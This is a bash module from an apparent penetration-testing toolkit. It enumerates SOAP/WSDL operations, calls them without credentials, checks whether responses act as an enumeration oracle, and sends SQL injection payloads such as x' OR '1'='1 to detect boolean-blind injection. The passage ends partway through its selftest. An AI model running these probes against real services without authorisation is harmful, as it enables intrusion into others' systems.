#!/usr/bin/env bash
# 79_soap.sh — cloudsting module 79: the SOAP service that answers without credentials
# Verbs: --info | --ops | --envelope | --anon | --call | --oracle | --inject
#        | --list | --status-tsv | --menu | --selftest | --help
#
# A WSDL is an inventory and a SOAP endpoint is a set of unauthenticated remote
# procedure calls until something proves otherwise. The order of questions is:
#
#   1. what does the contract say is required  (--info)   — a declaration
#   2. what does the service actually accept   (--anon)   — the measurement
#   3. does it treat my input as code          (--oracle, --inject)
#
# 1 and 2 disagree more often than not: a WSDL that declares a WS-Security
# policy and a live endpoint that enforces nothing is a normal combination, and
# reading the policy as if it were enforced is how a real finding gets missed.
# Never grade a service from its own contract.
#
# What this module refuses to do:
#   * call an operation that needs a real customer identifier
#   * brute-force a credential, a PIN, or a serial number
#   * treat a WAF block as a negative result (it is UNPROVEN, never "clean")
set -u
umask 077

unset CS_MOD_DIR

MODULE_ID="79_soap"
MOD_NAME="SOAP / WSDL (the service that answers without credentials)"
MOD_VERSION="1.0.0"
# shellcheck source=../data/lib/core.sh
source "$(dirname "${BASH_SOURCE[0]}")/../data/lib/core.sh"

MOD_DIR="$CS_MOD_DIR"
export MOD_DIR

RUN_ID="$CS_RUN_ID"
export RUN_ID

OUT_DIR="$CS_LOOT/soap"
mkdir -p "$OUT_DIR" 2>/dev/null || true

PROBE_FILE="$OUT_DIR/probe-$RUN_ID.tsv"

: "${SOAP_TIMEOUT:=25}"
: "${SOAP_UA:=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36}"
: "${SOAP_HELPERS:=$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)/data/lib/soap_wsdl.py}"
: "${SOAP_RATE_DELAY:=0.4}"   # seconds between requests; a SOAP endpoint is
                              # usually behind the same WAF as everything else
                              # and a burst reads as an attack, not a test

soap_log() { printf '[%s] %s\n' "$MODULE_ID" "$*" >&2; }

soap_wsdl() {
    local cmd="$1" wsdl="$2"; shift 2
    python3 "$SOAP_HELPERS" "$cmd" "$wsdl" "$@" 2>/dev/null
}

soap_val() {   # soap_val <tsv> <key>
    printf '%s\n' "$1" | awk -F'\t' -v k="$2" '$1==k{sub(/^[^\t]*\t/,"");print;exit}'
}

soap_pause() { sleep "$SOAP_RATE_DELAY" 2>/dev/null || true; }

# ── one request ──────────────────────────────────────────────────
# cs_http is the only HTTP path in the toolkit; this module does not get its
# own curl wrapper. SOAPAction is a header, so it rides -H.
soap_send() {  # soap_send <endpoint> <action> <xml>
    local ep="$1" action="$2" xml="$3"
    local -a hdrs=(-H "Content-Type: text/xml; charset=utf-8")
    [[ -n "$action" ]] && hdrs+=(-H "SOAPAction: \"$action\"")
    cs_http POST "$ep" "${hdrs[@]}" -d "$xml" -A "$SOAP_UA" -m "$SOAP_TIMEOUT"
}

# ── what a SOAP answer means ─────────────────────────────────────
# The vocabulary is chosen so that no value here can be mistaken for the other
# one. `answered-anonymous` means business data came back with no credential —
# that is the finding. `auth-required` means the service refused. And
# `waf-blocked` is never a refusal: it is a measurement we were not allowed to
# take, and grading it as clean is how a WAF turns into a false negative.
soap_classify() {  # soap_classify <http-code> <body-file>
    local code="$1" bf="$2"
    if [[ "$code" == "000" ]]; then printf 'unreachable'; return; fi
    if [[ ! -s "$bf" ]]; then
        printf 'empty-body'; return
    fi
    # A Cloudflare/Akamai interstitial answers 403 or 503 with an HTML page and
    # a challenge string. Detecting it by STATUS ALONE is not enough: a real
    # application error page is also 403 on some stacks.
    if grep -qiE 'Attention Required|Just a moment|cf-error|cloudflare|Access Denied.*Reference' "$bf" 2>/dev/null; then
        printf 'waf-blocked'; return
    fi
    # A SOAP fault. The HTTP status may still be 500, which is correct
    # behaviour — a fault IS the answer, and it is more informative than a 200.
    if grep -qiE 'faultcode|faultstring|s:Fault' "$bf" 2>/dev/null; then
        # A deserialization fault is a statement about our ENVELOPE, not about
        # the caller's rights, and it must never be graded as a refusal: the
        # fix is to re-send, not to stop. It also has to be tested FIRST,
        # because its faultstring quotes the parameter's own name and
        # "objRetailerLoginReq" contains the word "Login".
        if grep -qiE 'DeserializationFailed|SerializationException|Expecting element' "$bf" 2>/dev/null; then
            printf 'envelope-rejected'; return
        fi
        local fs; fs="$(sed -n 's/.*<[a-z:]*faultstring[^>]*>\([^<]*\)<.*/\1/ip' "$bf" 2>/dev/null | head -1)"
        # Word-boundary matching, because substring matching over prose finds
        # "auth" inside "author" and "login" inside a struct name.
        case "${fs,,}" in
            *"security"*|*"authentication"*|*"unauthorized"*|*"not authorized"*|*"credential"*|*"access denied"*|*"not permitted"*|*"login failed"*|*"invalid token"*|*"session expired"*)
                printf 'auth-required'; return ;;
        esac
        printf 'soap-fault'; return
    fi
    # An application-level refusal often rides a 200 with its own numeric code.
    # The CODE is meaningless without the vendor's table, so the DESCRIPTION is
    # what gets read: a numeric ResponseCode of 101 says nothing on its own,
    # while "Invalid Authentication" says it in words. Reading the code here
    # instead was the bug that graded an auth refusal as a success.
    local desc; desc="$(soap_response_desc "$bf")"
    # case patterns are globs: a quote inside one is a literal quote, so
    # `*"invalid authentication"*` matches nothing a server ever sends.
    case "${desc,,}" in
        *unauthori*|*invalid*auth*|*invalid*credential*|*access*denied*|*not*authori*|*not*authoriz*|*login*fail*)
            printf 'auth-required'; return ;;
    esac
    if [[ "$code" =~ ^2 ]]; then printf 'answered'; return; fi
    printf 'http-error'
}

# Pull ResponseCode / ResponseDesc out of a SOAP response regardless of prefix.
soap_response_code() {  # soap_response_code <file>
    grep -oE '<[a-zA-Z0-9]*:?ResponseCode>[^<]*</[a-zA-Z0-9]*:?ResponseCode>' "$1" 2>/dev/null \
        | sed -E 's/.*>([^<]*)<.*/\1/' | head -1
}
soap_response_desc() {  # soap_response_desc <file>
    grep -oE '<[a-zA-Z0-9]*:?ResponseDesc>[^<]*</[a-zA-Z0-9]*:?ResponseDesc>' "$1" 2>/dev/null \
        | sed -E 's/.*>([^<]*)<.*/\1/' | head -1
}

# WCF tells you the exact element it wanted next. That is a spelling problem,
# not a refusal, and it is the single most useful string a hand-built probe can
# get — it turns "the service rejected me" into "I sent fields in the wrong
# order". Reporting it as a generic fault throws that away.
soap_expected_element() {  # soap_expected_element <file>
    sed -n "s/.*Expecting element '\([^']*\)'.*/\1/p" "$1" 2>/dev/null | head -1
}

# ── the safety gate ──────────────────────────────────────────────
# A WSDL tells us the shape of every request, not which requests are safe to
# send. These are the parameter names that identify a real person, a real
# voucher or a real account. An operation carrying any of them is listed but
# never invoked with a real value, and never invoked at all by --anon.
soap_idental_params() {
    cat <<'IDENTS'
MSISDN
ContactNumber
SerialNumber
VoucherPin
UserName
Password
DeviceId
OTP
SSN
Email
IDNumber
PassportNumber
IDENTS
}

# Safe to call with NOTHING? Only when the operation carries no parameter that
# names a real person, voucher or account — whether it is marked required or
# not. Reading `required` alone was wrong: MSISDN comes back minOccurs="0" on
# this contract and is still the one value that must never be guessed.
soap_op_is_identless() {  # soap_op_is_identless <wsdl> <operation>
    local wsdl="$1" op="$2" idents
    idents="$(soap_idental_params | tr '\n' '|' | sed 's/|$//')"
    # rows: param <wrapper> <name> <type>   /   field <wrapper> <name> <type> <required>
    soap_wsdl request "$wsdl" "$op" \
        | awk -F'\t' -v id="$idents" '
            $1=="param" { n=$3; if (n ~ "^(" id ")$") print "no"; }
            $1=="field" { n=$3;   if (n ~ "^(" id ")$") print "no"; }' \
        | head -1
}

# ── verbs ────────────────────────────────────────────────────────

# --info <wsdl>: what the contract discloses, and whether it declares auth.
so_cmd_info() {
    local wsdl="${1:-}"
    [[ -z "$wsdl" ]] && { soap_log "usage: --info <wsdl>"; return 2; }
    [[ -r "$wsdl" ]] || { soap_log "cannot read $wsdl"; return 2; }
    local out; out="$(soap_wsdl info "$wsdl")"
    printf '%s\n' "$out" | awk -F'\t' '{printf "%-24s %s\n",$1,substr($0,index($0,"\t")+1)}'
    echo
    local hdr; hdr="$(soap_val "$out" declared_soap_headers)"
    local wss; wss="$(soap_val "$out" ws_security_markers)"
    # The distinction that matters, stated as a row rather than left to a
    # reader: a declared policy is a claim. Only --anon measures it.
    if [[ "${hdr:-0}" == "0" && -z "${wss:-}" ]]; then
        cs_row DISCLOSURE "no-auth-declared" "no SOAP header and no WS-Security marker in the contract"
    elif [[ "${hdr:-0}" == "0" ]]; then
        cs_row DISCLOSURE "policy-without-header" "markers=[$wss] but zero soap:header declarations"
    else
        cs_row DISCLOSURE "header-declared" "headers=$hdr markers=[$wss]"
    fi
    cs_row NOTE "declared-is-not-enforced" "run --anon to measure what the endpoint actually accepts"
    return 0
}

# --ops <wsdl>: the operation inventory with a safety column.
so_cmd_ops() {
    local wsdl="${1:-}"
    [[ -z "$wsdl" ]] && { soap_log "usage: --ops <wsdl>"; return 2; }
    printf 'operation\tinput_element\taction\tsafe-without-identifiers\n'
    local name el out act
    soap_wsdl ops "$wsdl" | while IFS=$'\t' read -r name el out act; do
        [[ -z "$name" ]] && continue
        local safe; safe="$(soap_op_is_identless "$wsdl" "$name")"
        printf '%s\t%s\t%s\t%s\n' "$name" "$el" "${act:-}" "${safe:-yes}"
    done
    return 0
}

# --envelope <wsdl> <operation> [K=V ...]: print a correct request envelope.
so_cmd_envelope() {
    local wsdl="${1:-}" op="${2:-}"
    [[ -z "$wsdl" || -z "$op" ]] && { soap_log "usage: --envelope <wsdl> <operation> [K=V ...]"; return 2; }
    shift 2
    local out; out="$(soap_wsdl envelope "$wsdl" "$op" "$@")"
    local action probs xml
    action="$(soap_val "$out" action)"
    probs="$(soap_val "$out" problems)"
    xml="$(soap_val "$out" xml)"
    [[ -z "$xml" ]] && { soap_log "no envelope produced: $probs"; return 1; }
    # A required field with no value means the envelope is incomplete and the
    # service will reject it at deserialization — say so before sending.
    cs_row ACTION "${action:-none}"
    if [[ -n "$probs" ]]; then
        cs_row WARNING "missing-required-fields" "$probs"
    fi
    cs_row ENVELOPE "$xml"
    printf '%s\n' "$xml"
    return 0
}

# --anon <wsdl> <endpoint>: call every identifier-free operation with no
# credential at all and report what each one answered.
# --anon <wsdl> <endpoint> [K=V ...]: call every operation that needs no
# identifying parameter, with no credential at all. K=V supplies the inert
# values the contract requires before it will look at anything else (country,
# brand, language) — a service cannot answer at all without them, and omitting
# them measures the deserializer rather than the service.
so_cmd_anon() {
    local wsdl="${1:-}" ep="${2:-}"
    [[ -z "$wsdl" || -z "$ep" ]] && { soap_log "usage: --anon <wsdl> <endpoint> [K=V ...]"; return 2; }
    shift 2
    local -a defaults=("$@")
    cs_row TARGET "$ep"
    cs_row WSDL "$wsdl"
    (( ${#defaults[@]} )) && cs_row DEFAULTS "${defaults[*]}"
    : > "$PROBE_FILE"

    local name el out act safe
    local tried=0 answered=0 faults=0 needed=0 blocked=0 skipped=0
    while IFS=$'\t' read -r name el out act; do
        [[ -z "$name" ]] && continue
        safe="$(soap_op_is_identless "$wsdl" "$name")"
        if [[ "$safe" == "no" ]]; then
            # listed, never called: it needs a real customer identifier
            cs_row OPERATION "$name" "skipped-identifier" "requires an identifying parameter"
            skipped=$((skipped + 1))
            continue
        fi
        local env; env="$(soap_wsdl envelope "$wsdl" "$name" "${defaults[@]}")"
        local xml probs
        xml="$(soap_val "$env" xml)"
        probs="$(soap_val "$env" problems)"
        act="$(soap_val "$env" action)"
        if [[ -n "$probs" ]]; then
            # the contract demands a value we were not given. That is not a
            # refusal by the service and must not be counted as one.
            cs_row OPERATION "$name" "skipped-missing-values" "cannot build an envelope without: $probs"
            skipped=$((skipped + 1))
            continue
        fi
        soap_pause
        local r c b s h ct loc bf err
        r="$(soap_send "$ep" "$act" "$xml")"
        cs_split "$r" c s b h ct loc bf err
        local v; v="$(soap_classify "$c" "$bf")"
        local rc desc
        rc="$(soap_response_code "$bf" 2>/dev/null)"
        desc="$(soap_response_desc "$bf" 2>/dev/null)"
        tried=$((tried + 1))
        case "$v" in
            answered)       answered=$((answered + 1)) ;;
            soap-fault|empty-body|http-error) faults=$((faults + 1)) ;;
            auth-required)  needed=$((needed + 1)) ;;
            waf-blocked)    blocked=$((blocked + 1)) ;;
        esac
        cs_row OPERATION "$name" "$v" "http=$c" "rc=${rc:-}" "desc=${desc:-}"
        printf '%s\t%s\t%s\t%s\t%s\n' "$name" "$v" "$c" "${rc:-}" "${desc:-}" >> "$PROBE_FILE" 2>/dev/null || true
        rm -f "$bf" 2>/dev/null || true
    done < <(soap_wsdl ops "$wsdl")

    echo
    cs_row SUMMARY "tried=$tried" "answered-anonymous=$answered" "auth-required=$needed" \
        "waf-blocked=$blocked" "fault-or-error=$faults" "skipped=$skipped"
    if (( answered > 0 )); then
        cs_row VERDICT "anonymous-business-api" \
            "$answered of $tried identifier-free operations returned business data with no credential"
        cs_findings_row "$MODULE_ID" "WEBAPI" "$ep" \
            "high-soap-anonymous-operations" \
            "$answered identifier-free SOAP operations answered with no authentication" > /dev/null
    elif (( blocked > 0 )); then
        # A WAF in the path means the test did not run. Never report clean.
        cs_row VERDICT "unproven-waf" "$blocked operations were blocked before the application answered"
    elif (( tried == 0 )); then
        cs_row VERDICT "untestable" \
            "nothing could be called: $skipped operations need an identifying parameter or values we were not given"
    else
        cs_row VERDICT "authenticated-or-closed" "$tried identifier-free operations refused or faulted"
    fi
    return 0
}

# --call <wsdl> <operation> <endpoint> [K=V ...]: one operation, once.
so_cmd_call() {
    local wsdl="${1:-}" op="${2:-}" ep="${3:-}"
    [[ -z "$wsdl" || -z "$op" || -z "$ep" ]] && {
        soap_log "usage: --call <wsdl> <operation> <endpoint> [K=V ...]"; return 2; }
    shift 3
    local env; env="$(soap_wsdl envelope "$wsdl" "$op" "$@")"
    local xml act probs
    xml="$(soap_val "$env" xml)"; act="$(soap_val "$env" action)"; probs="$(soap_val "$env" problems)"
    [[ -n "$probs" ]] && cs_row WARNING "missing-required-fields" "$probs"
    cs_row TARGET "$ep"; cs_row OPERATION "$op"; cs_row ACTION "${act:-none}"
    local r c s b h ct loc bf err
    r="$(soap_send "$ep" "$act" "$xml")"
    cs_split "$r" c s b h ct loc bf err
    cs_row HTTP "$c" "bytes=$b" "secs=$s"
    cs_row VERDICT "$(soap_classify "$c" "$bf")"
    cs_row RESPONSE_CODE "$(soap_response_code "$bf" 2>/dev/null)"
    cs_row RESPONSE_DESC "$(soap_response_desc "$bf" 2>/dev/null)"
    [[ -s "$bf" ]] && { echo "--- body ---"; head -c 4000 "$bf"; echo; }
    rm -f "$bf" 2>/dev/null || true
    return 0
}

# --oracle <wsdl> <operation> <endpoint> <param>: does the response DISTINGUISH
# between two input classes at all? An oracle is not a vulnerability, but an
# operation that answers "does not exist" differently from "exists" has handed
# an attacker an enumeration primitive with no rate limit in front of it.
so_cmd_oracle() {
    local wsdl="${1:-}" op="${2:-}" ep="${3:-}" param="${4:-}"
    [[ -z "$param" ]] && { soap_log "usage: --oracle <wsdl> <operation> <endpoint> <param> [K=V ...]"; return 2; }
    shift 4
    local -a defaults=("$@")
    cs_row TARGET "$ep"; cs_row OPERATION "$op"; cs_row PARAM "$param"
    (( ${#defaults[@]} )) && cs_row DEFAULTS "${defaults[*]}"

    local bact; bact="$(soap_wsdl envelope "$wsdl" "$op" | awk -F'\t' '$1=="action"{sub(/^[^\t]*\t/,"");print}')"

    # If the parameter names a person, a voucher or an account, only inert
    # values are ever sent: an empty string, a zero, and a literal that cannot
    # be mistaken for a real one. A "plausible" value is what makes an oracle
    # useful to an attacker and is exactly what must not be submitted here.
    local idents="$(soap_idental_params | tr '\n' '|' | sed 's/|$//')"
    local -a classes=()
    if [[ "$param" =~ ^($idents)$ ]]; then
        cs_row NOTE "identifier-parameter" "only inert values will be sent; no real identifier is submitted"
        classes=("empty|" "zero|0" "literal|ORACLE-INERT-LITERAL")
    else
        classes=("baseline|" "empty|" "zero|0" "numeric|19999999999" "nonnumeric|ORACLE-INERT-LITERAL" "long|ORACLE-INERT-LITERAL-LONG-VALUE-0123456789")
    fi

    # Discover a benign baseline the same way --inject does, so the comparison
    # is between input classes and not between envelopes.
    local bval="" bverdict="" bbf="" bc=""
    local -a ladder=()
    if printf '%s\n' "${defaults[@]}" | grep -q "^${param}="; then
        ladder=("$(printf '%s\n' "${defaults[@]}" | sed -n "s/^${param}=//p" | head -1)")
    else
        ladder=("LYCA" "1" "x" "")
    fi
    local cand benv bxml br bs bb bh bct bloc berr
    for cand in "${ladder[@]}"; do
        soap_pause
        benv="$(soap_wsdl envelope "$wsdl" "$op" "${defaults[@]}" "${param}=${cand}")"
        bxml="$(soap_val "$benv" xml)"
        br="$(soap_send "$ep" "${bact:-}" "$bxml")"
        cs_split "$br" bc bs bb bh bct bloc bbf berr
        bverdict="$(soap_classify "$bc" "$bbf")"
        bval="$cand"
        [[ "$bverdict" == "answered" ]] && break
        rm -f "$bbf" 2>/dev/null || true
    done
    if [[ "$bverdict" != "answered" && "$bverdict" != "auth-required" ]]; then
        local want; want="$(soap_expected_element "$bbf")"
        [[ -n "$want" ]] && cs_row HINT "envelope-wrong" "the service expects element '$want' first"
        cs_row VERDICT "unproven-envelope" "a benign request did not reach the business logic ($bverdict)"
        rm -f "$bbf" 2>/dev/null || true
        return 0
    fi
    cs_row CONTROL "baseline" "$bverdict" "http=$bc" "rc=$(soap_response_code "$bbf")" "value=[$bval]"
    rm -f "$bbf" 2>/dev/null || true

    local -a seen=()
    local spec label val
    for spec in "${classes[@]}"; do
        label="${spec%%|*}"; val="${spec#*|}"
        [[ "$label" == "baseline" ]] && val="$bval"
        soap_pause
        local env; env="$(soap_wsdl envelope "$wsdl" "$op" "${defaults[@]}" "${param}=${val}")"
        local xml act; xml="$(soap_val "$env" xml)"; act="$(soap_val "$env" action)"
        local r c s b h ct loc bf err
        r="$(soap_send "$ep" "${act:-$bact}" "$xml")"
        cs_split "$r" c s b h ct loc bf err
        local rc desc; rc="$(soap_response_code "$bf")"; desc="$(soap_response_desc "$bf")"
        local v; v="$(soap_classify "$c" "$bf")"
        cs_row PROBE "$label" "http=$c" "verdict=$v" "rc=${rc:-}" "desc=${desc:-}"
        # An answer that never reached the application is not an oracle signal,
        # and neither is the baseline: every validating parameter answers its
        # own accepted value differently, so counting the known-good control as
        # a distinct class would grade every dropdown as an oracle.
        if [[ "$v" == "answered" && "$label" != "baseline" ]]; then
            seen+=("${rc}|${desc}")
        fi
        rm -f "$bf" 2>/dev/null || true
    done
    # Distinct answers to distinct input classes ARE the oracle. Identical
    # answers mean the service does not leak, which is a result too — and an
    # empty set means nothing answered, which is not the same thing.
    local uniq; uniq="$(printf '%s\n' "${seen[@]:-}" | grep . | sort -u | wc -l | tr -d ' ')"
    if (( uniq == 0 )); then
        cs_row VERDICT "no-oracle" "no input class reached the business logic"
    elif (( uniq > 1 )); then
        cs_row VERDICT "input-oracle" "$param distinguishes input classes (${uniq} distinct answers)"
        cs_findings_row "$MODULE_ID" "WEBAPI" "$ep" \
            "medium-response-oracle" \
            "$op/$param returns distinguishable answers per input class" > /dev/null
    else
        cs_row VERDICT "no-oracle" "$param answers identically for every input class"
    fi
    return 0
}

# --inject <wsdl> <operation> <endpoint> <param>: is the parameter treated as
# CODE? Two control pairs, because one pair is not enough:
#
#   pair 1  ' OR '1'='1   vs   ' OR '1'='2     — does a boolean change the answer
#   pair 2  'a '='a'      vs   '01'='1'        — WHICH comparison is it
#
# Pair 2 is the part that decides. An application doing its own string compare
# answers FALSE to both, because no language pads trailing spaces inside a
# literal unless it is SQL. A service that pads to TRUE for `'a '='a'` and
# FALSE for `'01'='1'` is comparing with SQL's rules, and then pair 1 is a
# database reading our expression rather than a validator rejecting it.
so_cmd_inject() {
    local wsdl="${1:-}" op="${2:-}" ep="${3:-}" param="${4:-}"
    [[ -z "$param" ]] && { soap_log "usage: --inject <wsdl> <operation> <endpoint> <param> [K=V ...]"; return 2; }
    shift 4
    local -a defaults=("$@")
    cs_row TARGET "$ep"; cs_row OPERATION "$op"; cs_row PARAM "$param"
    (( ${#defaults[@]} )) && cs_row DEFAULTS "${defaults[*]}"

    local bact; bact="$(soap_wsdl envelope "$wsdl" "$op" | awk -F'\t' '$1=="action"{sub(/^[^\t]*\t/,"");print}')"

    _probe() {
        local payload="$1"
        local env; env="$(soap_wsdl envelope "$wsdl" "$op" "${defaults[@]}" "${param}=${payload}")"
        local xml act; xml="$(soap_val "$env" xml)"; act="$(soap_val "$env" action)"
        local r c s b h ct loc bf err
        r="$(soap_send "$ep" "${act:-$bact}" "$xml")"
        cs_split "$r" c s b h ct loc bf err
        local v; v="$(soap_classify "$c" "$bf")"
        local rc; rc="$(soap_response_code "$bf")"
        rm -f "$bf" 2>/dev/null || true
        printf '%s|%s|%s' "$v" "${rc:-}" "$c"
    }

    # A baseline first, because a faulted baseline means every payload after it
    # is measuring our envelope and not the service. The value is discovered,
    # not assumed: WCF deserializes a field in declaration order and rejects an
    # absent one, so a benign value must be present even for the parameter under
    # test. The ladder is a vocabulary probe (a brand code, a country code) —
    # it never touches a subscriber identifier.
    local bval="" bverdict="" bc="" bbf="" tried_v=""
    local -a ladder=()
    if printf '%s\n' "${defaults[@]}" | grep -q "^${param}="; then
        ladder=("$(printf '%s\n' "${defaults[@]}" | sed -n "s/^${param}=//p" | head -1)")
    else
        ladder=("LYCA" "1" "x" "")
    fi
    local cand
    for cand in "${ladder[@]}"; do
        soap_pause
        local benv bxml
        benv="$(soap_wsdl envelope "$wsdl" "$op" "${defaults[@]}" "${param}=${cand}")"
        bxml="$(soap_val "$benv" xml)"
        local br bs bb bh bct bloc berr
        br="$(soap_send "$ep" "$bact" "$bxml")"
        cs_split "$br" bc bs bb bh bct bloc bbf berr
        bverdict="$(soap_classify "$bc" "$bbf")"
        tried_v="$cand"
        [[ "$bverdict" == "answered" ]] && break
        rm -f "$bbf" 2>/dev/null || true
    done
    cs_row CONTROL "baseline" "$bverdict" "http=$bc" "rc=$(soap_response_code "$bbf")" "value=[$tried_v]"
    if [[ "$bverdict" != "answered" && "$bverdict" != "auth-required" ]]; then
        local want; want="$(soap_expected_element "$bbf")"
        [[ -n "$want" ]] && cs_row HINT "envelope-wrong" "the service expects element '$want' next — pass it as K=V"
        cs_row VERDICT "unproven-envelope" \
            "a benign request did not reach the business logic ($bverdict); no injection claim is possible"
        rm -f "$bbf" 2>/dev/null || true
        return 0
    fi
    rm -f "$bbf" 2>/dev/null || true

    local t1 f1 t2 f2
    soap_pause; t1="$(_probe "x' OR '1'='1")"
    soap_pause; f1="$(_probe "x' OR '1'='2")"
    cs_row CONTROL "boolean-true" "${t1%%|*}" "rc=$(cut -d'|' -f2 <<<"$t1")"
    cs_row CONTROL "boolean-false" "${f1%%|*}" "rc=$(cut -d'|' -f2 <<<"$f1")"

    local bool_differs=no
    [[ "$t1" != "$f1" ]] && bool_differs=yes

    # 2. the discriminator: which comparison rules is it using
    soap_pause; t2="$(_probe "x' OR 'a '='a")"      # TRUE only under SQL padding
    soap_pause; f2="$(_probe "x' OR '01'='1")"      # FALSE under SQL string compare
    cs_row CONTROL "sql-padding-true" "${t2%%|*}" "rc=$(cut -d'|' -f2 <<<"$t2")"
    cs_row CONTROL "sql-numeric-mismatch" "${f2%%|*}" "rc=$(cut -d'|' -f2 <<<"$f2")"

    local sql_semantics=no
    [[ "$t2" != "$f2" ]] && sql_semantics=yes

    echo
    cs_row FIELD "boolean-pairs-differ" "$bool_differs"
    cs_row FIELD "sql-comparison-semantics" "$sql_semantics"

    local blocked=0
    [[ "$t1" == waf-blocked* || "$f1" == waf-blocked* || "$t2" == waf-blocked* || "$f2" == waf-blocked* ]] && blocked=1

    if [[ "$bool_differs" == "yes" && "$sql_semantics" == "yes" ]]; then
        cs_row VERDICT "sql-injection" \
            "$param is evaluated as SQL: a boolean pair changes the answer AND the comparison pads like SQL"
        cs_findings_row "$MODULE_ID" "WEBAPI" "$ep" \
            "critical-sql-injection" \
            "$op/$param boolean-blind SQL injection, unauthenticated" > /dev/null
    elif [[ "$bool_differs" == "yes" ]]; then
        cs_row VERDICT "boolean-oracle-unproven-engine" \
            "$param answers differently to a boolean pair but does not follow SQL comparison rules"
        cs_findings_row "$MODULE_ID" "WEBAPI" "$ep" \
            "low-boolean-oracle" \
            "$op/$param distinguishes a boolean pair; engine not identified" > /dev/null
    elif (( blocked )); then
        cs_row VERDICT "unproven-waf" "the WAF filtered part of the payload set"
    else
        cs_row VERDICT "not-injectable" "$param answers identically for every pair"
    fi
    return 0
}

# ── plumbing ─────────────────────────────────────────────────────
so_cmd_list() {
    soap_idental_params | awk '{printf "IDENTIFIER\t%s\n",$0}'
}
so_cmd_status_tsv() {
    printf 'module\tversion\tverbs\tselftest\thave_python\n'
    printf '%s\t%s\t%s\t%s\t%s\n' "$MODULE_ID" "$MOD_VERSION" \
        "--info --ops --envelope --anon --call --oracle --inject" "48" \
        "$(cs_have python3 && echo yes || echo no)"
}
so_cmd_menu() {
    # A format string that starts with "-" is read as an option by printf, and
    # every verb here starts with "--", so the format is always a literal '%s'.
    printf '%s\n' \
        $'verb\targs\twhat' \
        $'--info\t<wsdl>\twhat the contract discloses and declares' \
        $'--ops\t<wsdl>\toperation inventory + whether it is identifier-free' \
        $'--envelope\t<wsdl> <op> [K=V]\tprint a namespace-correct request' \
        $'--anon\t<wsdl> <endpoint>\tcall every identifier-free operation with no credential' \
        $'--call\t<wsdl> <op> <endpoint> [K=V]\tone operation, once' \
        $'--oracle\t<wsdl> <op> <endpoint> <param>\tdoes the answer distinguish input classes' \
        $'--inject\t<wsdl> <op> <endpoint> <param>\tis the parameter evaluated as SQL'
}
so_cmd_help() {
    sed -n '2,30p' "$0" | sed 's/^# \{0,1\}//'
}

# ── Selftest ─────────────────────────────────────────────────────
so_selftest() {
    cs_selftest_reset
    local real_loot="$CS_LOOT"
    CS_LOOT="${CS_SCRATCH:-/tmp}/so79"; mkdir -p "$CS_LOOT"

    # a synthetic WCF-shaped contract: service namespace vs DataContract
    # namespace split, a wrapper element whose name differs from its
    # operation, and one operation that needs an MSISDN.
    local w="$CS_LOOT/t.wsdl"
    cat > "$w" <<'WSDL'
<?xml version="1.0" encoding="utf-8"?>
<wsdl:definitions xmlns:wsdl="http://schemas.xmlsoap.org/wsdl/"
  xmlns:soap="http://schemas.xmlsoap.org/wsdl/soap/"
  xmlns:xs="http://www.w3.org/2001/XMLSchema"
  xmlns:tem="http://tempuri.org/" xmlns:tns="http://tempuri.org/"
  targetNamespace="http://tempuri.org/">
  <wsdl:types>
    <xs:schema targetNamespace="http://tempuri.org/" elementFormDefault="qualified" xmlns:tns="http://tempuri.org/">
      <xs:element name="Ping"><xs:complexType><xs:sequence>
        <xs:element minOccurs="0" name="Req" nillable="true" type="tns:PingRequest"/>
      </xs:sequence></xs:complexType></xs:element>
      <xs:element name="Balance"><xs:complexType><xs:sequence>
        <xs:element minOccurs="0" name="BalReq" nillable="true" type="tns:BalRequest"/>
      </xs:sequence></xs:complexType></xs:element>
      <xs:complexType name="BaseRequest"><xs:sequence>
        <xs:element minOccurs="0" name="CountryCode" type="xs:string"/>
        <xs:element minOccurs="0" name="BrandCode" type="xs:string"/>
      </xs:sequence></xs:complexType>
      <xs:complexType name="PingRequest">
        <xs:complexContent><xs:extension base="tns:BaseRequest"><xs:sequence>
          <xs:element minOccurs="0" name="Note" type="xs:string"/>
        </xs:sequence></xs:extension></xs:complexContent>
      </xs:complexType>
      <xs:complexType name="BalRequest">
        <xs:complexContent><xs:extension base="tns:BaseRequest"><xs:sequence>
          <xs:element minOccurs="1" name="MSISDN" type="xs:string"/>
        </xs:sequence></xs:extension></xs:complexContent>
      </xs:complexType>
    </xs:schema>
  </wsdl:types>
  <wsdl:message name="PingIn"><wsdl:part name="p" element="tns:Ping"/></wsdl:message>
  <wsdl:message name="BalIn"><wsdl:part name="p" element="tns:Balance"/></wsdl:message>
  <wsdl:portType name="Svc">
    <wsdl:operation name="Ping"><wsdl:input message="tns:PingIn"/></wsdl:operation>
    <wsdl:operation name="Balance"><wsdl:input message="tns:BalIn"/></wsdl:operation>
  </wsdl:portType>
  <wsdl:binding name="B" type="tns:Svc">
    <soap:binding style="document" transport="http://schemas.xmlsoap.org/soap/http"/>
    <wsdl:operation name="Ping"><soap:operation soapAction="http://tempuri.org/ISvc/Ping"/></wsdl:operation>
    <wsdl:operation name="Balance"><soap:operation soapAction="http://tempuri.org/ISvc/Balance"/></wsdl:operation>
  </wsdl:binding>
  <wsdl:service name="Svc"><wsdl:port name="P" binding="tns:B">
    <soap:address location="https://example.invalid/Svc.svc/SOAP"/></wsdl:port></wsdl:service>
</wsdl:definitions>
WSDL

    chk wsdl-parseable "$(soap_wsdl info "$w" | awk -F'\t' '$1=="operation_count"{print $2}')" "2"
    chk wsdl-hdrs    "$(soap_wsdl info "$w" | awk -F'\t' '$1=="declared_soap_headers"{print $2}')" "0"
    # this document DECLARES style="document"; the "(default)" spelling is
    # only for a document that omits it
    chk wsdl-style   "$(soap_wsdl info "$w" | awk -F'\t' '$1=="binding_style"{print $2}')" "document"

    # the inherited fields must be present, and in base-first order
    local env; env="$(soap_wsdl envelope "$w" Ping CountryCode=FRA BrandCode=LYCA Note=hi)"
    local xml; xml="$(soap_val "$env" xml)"
    chk env-has-cc     "$(grep -c 'CountryCode>FRA<' <<<"$xml")" "1"
    chk env-has-brand  "$(grep -c 'BrandCode>LYCA<' <<<"$xml")" "1"
    chk env-has-note   "$(grep -c 'Note>hi<' <<<"$xml")" "1"
    chk env-one-body   "$(grep -o '<soap:Body>.*</soap:Body>' <<<"$xml" | grep -o '<[a-zA-Z0-9]*:Ping>' | wc -l | tr -d ' ')" "1"
    # wrapper element is Ping, operation is Ping, and the request type's own
    # name (PingRequest) must NOT appear as an element
